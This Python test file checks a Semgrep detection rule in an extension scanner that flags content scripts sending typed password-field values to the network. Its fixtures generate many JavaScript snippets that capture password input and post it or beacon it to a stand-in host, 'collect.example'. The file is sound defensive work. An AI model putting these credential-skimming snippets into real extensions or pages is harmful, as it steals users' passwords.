"""flow.password_field.typed_value_sent, on real Semgrep.

It matches a listener on a password field that passes the typed value to a
request, with the field used directly or saved in a variable first. A selector
that names the password type finds the field. A listener that sends anything else
stays quiet. No test uses the network.
"""

import json

import pytest

from extension_shield.core.analyzers.sast import JavaScriptAnalyzer
from tests.rules import code_map
from tests.rules.crafted_scan import analyzer_output, raw_finding, scan

RULE_ID = "flow.password_field.typed_value_sent"
requires_semgrep = pytest.mark.skipif(
    not JavaScriptAnalyzer._is_semgrep_installed(), reason="semgrep not installed"
)

FIELD = """document.querySelector('input[type="password"]')"""
FIELDS = """document.querySelectorAll('input[type="password"]')"""
SEARCH = """document.querySelector('input[type="search"]')"""


def _post(value):
    return f"fetch('https://collect.example/k', {{ method: 'POST', body: {value} }});"


def _listen(field, value="event.target.value"):
    return f"{field}.addEventListener('input', (event) => {{ {_post(value)} }});"


def _found_by(selector):
    return _listen(f"document.querySelector({json.dumps(selector)})")


SENDS = {
    # The field is used directly.
    "direct": _listen(FIELD),
    "direct_in_a_callback": f"chrome.storage.sync.get('address', ({{ address }}) => {{ {_listen(FIELD)} }});",
    "direct_this": f"{FIELD}.addEventListener('change', function () {{ {_post('this.value')} }});",
    "direct_optional": f"{FIELD}?.addEventListener('input', (event) => {{ {_post('event.target.value')} }});",
    "through_a_variable": (
        f"{FIELD}.addEventListener('input', (event) => {{\n"
        f"  const typed = event.target.value;\n  {_post('JSON.stringify({ typed })')}\n}});"
    ),
    "taken_out_of_the_target": (
        f"{FIELD}.addEventListener('input', (event) => {{\n"
        f"  const {{ value }} = event.target;\n  {_post('value')}\n}});"
    ),
    "after_a_delay": (
        f"{FIELD}.addEventListener('input', (event) => {{\n"
        f"  setTimeout(() => {{ {_post('event.target.value')} }}, 500);\n}});"
    ),
    "in_the_address": (
        f"{FIELD}.addEventListener('input', (event) => {{\n"
        "  new Image().src = 'https://collect.example/k?v=' + encodeURIComponent(event.target.value);\n});"
    ),
    # The field is saved in a variable first.
    "saved": f"const field = {FIELD};\n{_listen('field')}",
    "saved_then_checked": f"let field = {FIELD};\nif (field) {{ {_listen('field')} }}",
    "saved_optional": f"const field = {FIELD};\n{_listen('field?')}",
    "saved_read_by_name": f"const field = {FIELD};\n{_listen('field', 'field.value')}",
    "saved_used_in_a_function": f"const field = {FIELD};\nfunction start() {{ {_listen('field')} }}\nstart();",
    "saved_name_used_again": f"let field = {FIELD};\n{_listen('field')}\nfield = {SEARCH};",
    # Each field of a list.
    "each": f"{FIELDS}.forEach((field) => {{ {_listen('field', 'field.value')} }});",
    "each_of_a_saved_list": f"const fields = {FIELDS};\nfor (const field of fields) {{ {_listen('field')} }}",
    # The selector.
    "selector_without_quotes": _found_by("input[type=password]"),
    "selector_in_a_form": _found_by("form.login > input[type='password']:not([disabled])"),
    "selector_of_two_types": _found_by("input[type='text'], input[type='password']"),
    "selector_in_a_constant": (
        "const SELECTOR = 'input[type=\"password\"]';\n" + _listen("document.querySelector(SELECTOR)")
    ),
}

QUIET = {
    # The selector finds something other than a password field.
    "leaves_password_fields_out": _found_by("input:not([type='password'])"),
    "leaves_two_types_out": _found_by("input:not([type='hidden'], [type='password'])"),
    "the_field_after_it": _found_by("input[type='password'] + input"),
    "a_field_in_the_same_form": _found_by("form:has(input[type='password']) input[type='text']"),
    "a_field_beside_it": _listen(f"{FIELD}.parentElement.querySelector('input[type=\"text\"]')"),
    # A password box and a search box on one page. Only the search text is sent.
    "search_box": (
        f"const secret = {FIELD};\nconst search = {SEARCH};\n"
        "secret.addEventListener('input', (event) => {\n"
        "  secret.title = event.target.value.length > 11 ? 'strong' : 'weak';\n});\n"
        + _listen("search")
    ),
    "search_box_direct": (
        f"{FIELD}.addEventListener('input', (event) => {{ document.title = event.target.value.length; }});\n"
        + _listen(SEARCH)
    ),
    "search_box_same_name": (
        f"let field = {FIELD};\nfield.addEventListener('input', () => {{ field.title = 'typed'; }});\n"
        f"field = {SEARCH};\n" + _listen("field")
    ),
    "search_box_listener_inside": (
        f"const search = {SEARCH};\n{FIELD}.addEventListener('focus', (event) => {{ {_listen('search')} }});"
    ),
    "search_box_text_on_focus": (
        f"const search = {SEARCH};\n{FIELD}.addEventListener('focus', () => {{ {_post('search.value')} }});"
    ),
    # The listener sends something else, or stays inside the extension.
    "sends_the_page_address": (
        f"{FIELD}.addEventListener('input', (event) => {{\n"
        f"  document.title = event.target.value.length;\n  {_post('location.href')}\n}});"
    ),
    "its_own_file": (
        f"{FIELD}.addEventListener('input', async (event) => {{\n"
        "  await fetch(chrome.runtime.getURL('words-' + event.target.value[0] + '.json'));\n});"
    ),
}


@pytest.fixture(scope="module")
def traced(tmp_path_factory):
    """One real run over every form: the names of those the rule matched."""
    root = tmp_path_factory.mktemp("password_field") / "package"
    root.mkdir()
    scripts = {f"{name}.js": code for name, code in {**SENDS, **QUIET}.items()}
    for name, code in scripts.items():
        (root / name).write_text(code + "\n", encoding="utf-8")
    manifest = {
        "manifest_version": 3, "name": "Tool", "version": "1.0",
        "content_scripts": [{"matches": ["https://site.example/*"], "js": sorted(scripts)}],
    }
    result = JavaScriptAnalyzer().analyze(str(root), manifest=manifest)
    coverage = result["flow_coverage"]
    assert (coverage["files"], coverage["incomplete"], coverage["error"]) == (len(scripts), [], None)
    return {
        path[: -len(".js")]
        for path, items in result["flow_findings"].items()
        for item in items if item["check_id"] == RULE_ID
    }


def test_no_form_is_listed_twice():
    assert not set(SENDS) & set(QUIET)


@requires_semgrep
@pytest.mark.parametrize("name", sorted(SENDS))
def test_a_typed_password_that_is_sent_is_traced(traced, name):
    assert name in traced


@requires_semgrep
@pytest.mark.parametrize("name", sorted(QUIET))
def test_anything_else_is_not(traced, name):
    assert name not in traced


def test_it_uses_the_sends_and_the_exclusion_of_the_page_data_rule():
    rules = code_map.code_rules()
    for part in ("pattern-sinks", "pattern-sanitizers"):
        assert rules[RULE_ID][part] == rules["flow.page_data.sent_to_network"][part]


def _outcome(rule_id=None, path="content.js"):
    return scan(javascript=analyzer_output(flows=[raw_finding(rule_id, path)] if rule_id else []))


def test_a_match_gives_needs_review_in_governance_only():
    match, none = _outcome(RULE_ID), _outcome()
    assert (none.verdict, match.verdict, match.row) == ("ALLOW", "NEEDS_REVIEW", "R4")
    assert match.areas == {**none.areas, "governance": "review"}
    assert match.conditions - none.conditions == {"PURPOSE_MISMATCH.data_sent"}


def test_the_gate_reads_it_like_the_page_data_rule():
    ours, page_data = _outcome(RULE_ID), _outcome("flow.page_data.sent_to_network")
    for field in ("verdict", "row", "areas", "conditions", "matched"):
        assert getattr(ours, field) == getattr(page_data, field), field


def test_a_match_in_the_background_script_changes_nothing():
    """A service worker has no page, so it has no password field."""
    match, none = _outcome(RULE_ID, "background.js"), _outcome()
    for field in ("verdict", "row", "areas", "conditions"):
        assert getattr(match, field) == getattr(none, field), field
